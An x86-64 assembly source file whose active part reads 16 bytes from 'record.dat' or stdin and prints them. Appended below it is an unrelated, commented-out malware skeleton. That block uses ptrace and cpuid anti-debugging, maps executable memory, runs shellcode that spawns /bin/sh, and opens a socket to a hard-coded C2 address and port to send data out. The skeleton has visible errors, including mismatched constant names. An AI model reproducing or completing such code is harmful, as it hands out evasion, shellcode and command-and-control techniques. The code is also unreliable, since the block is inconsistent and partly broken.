section .data
    filename db "record.dat", 0
    errmsg db "Error message", 10
    errmsg_len equ $ - errmsg

section .bss
    buffer resb 16

section .text
    global _start

_start:
    mov rax, 2
    mov rdi, filename
    mov rsi, 0
    syscall

    cmp rax, 0
    jl use_stdin

    mov r12, rax
    jmp read_data

use_stdin:
    mov r12, 0

read_data:
    mov rax, 0
    mov rdi, r12
    mov rsi, buffer
    mov rdx, 16
    syscall

    cmp rax, 0
    jl error_exit

    mov rax, 1
    mov rdi, 1
    mov rsi, buffer
    mov rdx, 16
    syscall

    cmp rax, 0
    jl error_exit

    mov rax, 60
    xor rdi, rdi
    syscall

error_exit:
    mov rax, 1
    mov rdi, 1
    mov rsi, errmsg
    mov rdx, errmsg_len
    syscall

    mov rax, 60
    mov rdi, 1
    syscall


; section .text
;     global _start

; section .data
;     C2_IP equ 0x0100007F
;     C2_Port equ 0x5C11
;     SHELLCODE equ 0x601000

; _start:
;     mov eax, 0x1
;     cpuid 
;     test rax, 0x80000000
;     jnz exit

;     mov rax, 0x65
;     xor rdi, rdi
;     syscall
;     cmp rax, -1
;     je exit

;     mov rax, 0x39
;     syscall
;     test rax, rax
;     jnz parent_process

;     mov rax, 0x9
;     xor rdi, rdi
;     mov rsi, 0x1000
;     mov rdx, 0x7
;     mov r10, 0x22
;     mov r8, -1
;     xor r9, r9
;     syscall
;     mov r15, rax

;     jmp short shellcode_call

; shellcode_ret:
;     pop rsi
;     mov rcx, shellcode_end - shellcode_start
;     rep movsb
;     jmp r15

; shellcode_call:
;     call shellcode_ret

; shellcode_start:
;     db 0x48,0x31,0xff,0x48,0x31,0xf6,0x48,0x31,0xd2,0x48,0x31,0xc0,0x50,0x48,0xbb
;     db 0x2f,0x62,0x69,0x6e,0x2f,0x2f,0x73,0x68,0x53,0x48,0x89,0xe7,0x50,0x57,0x48
;     db 0x89,0xe6,0xb0,0x3b,0x0f,0x05

; shellcode_end:

; parent_process:
;     mov rax, 0x29
;     mov rdi, 0x2
;     mov rsi, 0x1
;     xor rdx, rdx
;     syscall
;     mov r14, rax

;     push C2_IP
;     push C2_PORT
;     mov rdi, r14
;     mov rsi, rsp
;     mov rdx, 0x10
;     mov rax, 0x2a
;     syscall

;     mov rax, 0x66
;     sub rsp, 0x40
;     mov rdi, rsp
;     mov rsi, 0x40
;     syscall

;     mov rax, 0x1
;     mov rdi, r14
;     mov rsi, rsp
;     mov rdx, 0x40
;     syscall

; exit:
;     mov rax, 0x3c
;     xor rdi, rdi
;     syscall

    